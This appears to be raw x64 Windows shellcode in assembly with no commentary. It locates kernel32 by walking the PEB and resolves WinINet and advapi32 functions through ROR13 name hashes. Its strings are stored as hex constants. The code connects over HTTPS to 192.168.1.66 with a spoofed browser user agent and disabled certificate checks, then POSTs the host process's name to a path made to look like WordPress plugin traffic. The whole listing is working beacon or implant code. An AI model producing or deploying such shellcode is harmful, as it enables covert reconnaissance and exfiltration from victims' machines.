start:
    cld
    push rbp
    push rbx
    push rsi
    push rdi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    sub rsp, 4096
    and rsp, 0xFFFFFFFFFFFFFFF0

peb_walk:
    mov rcx, 0x60
    mov r8, qword ptr gs:[rcx]
    mov rdi, [r8 + 0x18]
    mov rdi, [rdi + 0x30]

find_k32:
    mov rbx, [rdi + 0x10]
    mov rsi, [rdi + 0x40]
    mov rdi, [rdi]
    cmp byte ptr [rsi + 24], 0
    jne find_k32
    mov dl, 0x4b
    cmp byte ptr [rsi], dl
    jne find_k32
    mov r12, rbx

get_k32_apis:
    mov rcx, r12
    mov r8d, 0xec0e4e8e
    call lookup_api
    mov [rbp - 8], rax

    mov rcx, r12
    mov r8d, 0x0ffd97fb
    call lookup_api
    mov [rbp - 16], rax

    mov rcx, r12
    mov r8d, 0x45b06d76
    call lookup_api
    mov [rbp - 136], rax

load_wininet:
    mov rax, 0x2e74656e696e6977
    mov [rbp - 512], rax
    mov eax, 0x006c6c64
    mov [rbp - 504], eax
    lea rcx, [rbp - 512]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32
    mov r13, rax

get_wininet_apis:
    mov rcx, r13
    mov r8d, 0x57e84429
    call lookup_api
    mov [rbp - 24], rax

    mov rcx, r13
    mov r8d, 0x1e4be80e
    call lookup_api
    mov [rbp - 32], rax

    mov rcx, r13
    mov r8d, 0xf7de769f
    call lookup_api
    mov [rbp - 40], rax

    mov rcx, r13
    mov r8d, 0x2de6be9d
    call lookup_api
    mov [rbp - 48], rax

    mov rcx, r13
    mov r8d, 0xfa9b69c7
    call lookup_api
    mov [rbp - 56], rax

    mov rcx, r13
    mov r8d, 0xf5efa00d
    call lookup_api
    mov [rbp - 64], rax

load_advapi32:
    mov rax, 0x3233697061766461
    mov [rbp - 512], rax
    mov dword ptr [rbp - 504], 0x6c6c642e
    mov byte ptr [rbp - 500], 0
    lea rcx, [rbp - 512]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32
    mov r11, rax

get_advapi32_apis:
    mov rcx, r11
    mov r8d, 0x591ea70f
    call lookup_api
    mov [rbp - 72], rax

    mov rcx, r11
    mov r8d, 0xdbdb6e5a
    call lookup_api
    mov [rbp - 80], rax

inet_open:
    mov rax, 0x2f616c6c697a6f4d
    mov [rbp - 512], rax
    mov eax, 0x00302e35
    mov [rbp - 504], eax
    lea rcx, [rbp - 512]
    xor r9, r9
    xor r8, r8
    xor rdx, rdx
    sub rsp, 48
    mov qword ptr [rsp + 32], r9
    call [rbp - 24]
    add rsp, 48
    test rax, rax
    jz ti_done
    mov r14, rax

inet_connect:
    mov rax, 0x2e3836312e323931
    mov [rbp - 512], rax
    mov eax, 0x36362e31
    mov [rbp - 504], eax
    mov byte ptr [rbp - 500], 0
    lea rdx, [rbp - 512]
    mov rcx, r14
    mov r8, 443
    xor r9, r9
    sub rsp, 64
    mov qword ptr [rsp + 32], r9
    mov rax, 3
    mov qword ptr [rsp + 40], rax
    xor rax, rax
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], rax
    call [rbp - 32]
    add rsp, 64
    test rax, rax
    jz close_inet_session
    mov r15, rax

execute_payload:
    xor rcx, rcx
    lea rdx, [rbp - 1024]
    mov r8d, 1024
    sub rsp, 32
    call [rbp - 136]
    add rsp, 32
    test eax, eax
    jz .name_fail

    lea rsi, [rbp - 1024]
    mov rdi, rsi
    mov rbx, rsi
    mov ecx, eax

.scan_loop:
    test ecx, ecx
    jz .copy_base
    mov al, [rdi]
    cmp al, '\\'
    je .mark_base
    cmp al, '/'
    je .mark_base
.next_char:
    inc rdi
    dec ecx
    jmp .scan_loop

.mark_base:
    lea rbx, [rdi + 1]
    jmp .next_char

.copy_base:
    lea rdi, [rbp - 1024]
    mov rsi, rbx
    xor ecx, ecx

.copy_loop:
    mov al, [rsi]
    mov [rdi], al
    test al, al
    jz .set_len
    inc rsi
    inc rdi
    inc ecx
    jmp .copy_loop

.set_len:
    mov eax, ecx
    mov [rbp - 104], rax
    jmp post_result

.name_fail:
    mov rax, 0x006e776f6e6b6e75
    mov [rbp - 1024], rax
    mov eax, 7
    mov [rbp - 104], rax

post_result:
    mov eax, 0x54534f50
    mov dword ptr [rbp - 512], eax
    mov byte ptr [rbp - 508], 0
    lea rdx, [rbp - 512]

    mov rax, 0x772f65726168732f
    mov [rbp - 544], rax
    mov rax, 0x6e65746e6f632d70
    mov [rbp - 536], rax
    mov rax, 0x6e6967756c702f74
    mov [rbp - 528], rax
    mov rax, 0x0073
    mov [rbp - 520], rax
    lea r8, [rbp - 544]

    mov rcx, r15
    xor r9, r9
    sub rsp, 64
    mov qword ptr [rsp + 32], r9
    mov qword ptr [rsp + 40], r9
    mov eax, 0x84803000
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], r9
    call [rbp - 40]
    add rsp, 64
    test rax, rax
    jz close_inet_session
    mov [rbp - 112], rax

ssl_option:
    mov dword ptr [rbp - 120], 0x3380
    mov rcx, [rbp - 112]
    mov edx, 31
    lea r8, [rbp - 120]
    mov r9, 4
    sub rsp, 32
    call [rbp - 64]
    add rsp, 32

http_post:
    mov rcx, [rbp - 112]
    xor rdx, rdx
    xor r8, r8
    mov rax, [rbp - 104]
    lea r9, [rbp - 1024]
    sub rsp, 48
    mov qword ptr [rsp + 32], rax
    call [rbp - 48]
    add rsp, 48

close_http_request:
    mov rcx, [rbp - 112]
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32



close_inet_connect:
    mov rcx, r15
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32

close_inet_session:
    mov rcx, r14
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32

ti_done:
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rdi
    pop rsi
    pop rbx
    pop rbp
    ret

lookup_api:
    push rbx
    push rdi
    push rsi
    push r12

    mov rbx, rcx
    mov eax, [rbx + 0x3C]
    mov edi, [rbx + rax + 0x88]
    add rdi, rbx

    mov ecx, [rdi + 0x18]
    mov eax, [rdi + 0x20]
    add rax, rbx
    mov r12, rax

ti_name_scan:
    jecxz ti_api_miss
    dec ecx
    mov esi, [r12 + rcx * 4]
    add rsi, rbx
    xor eax, eax
    xor edx, edx

ti_ror13_loop:
    lodsb
    test al, al
    jz ti_hash_cmp
    ror edx, 13
    add edx, eax
    jmp ti_ror13_loop

ti_hash_cmp:
    cmp edx, r8d
    jne ti_name_scan

    mov eax, [rdi + 0x24]
    add rax, rbx
    movzx ecx, word ptr [rax + rcx * 2]

    mov eax, [rdi + 0x1C]
    add rax, rbx
    mov eax, [rax + rcx * 4]
    add rax, rbx

    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret

ti_api_miss:
    xor rax, rax
    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret
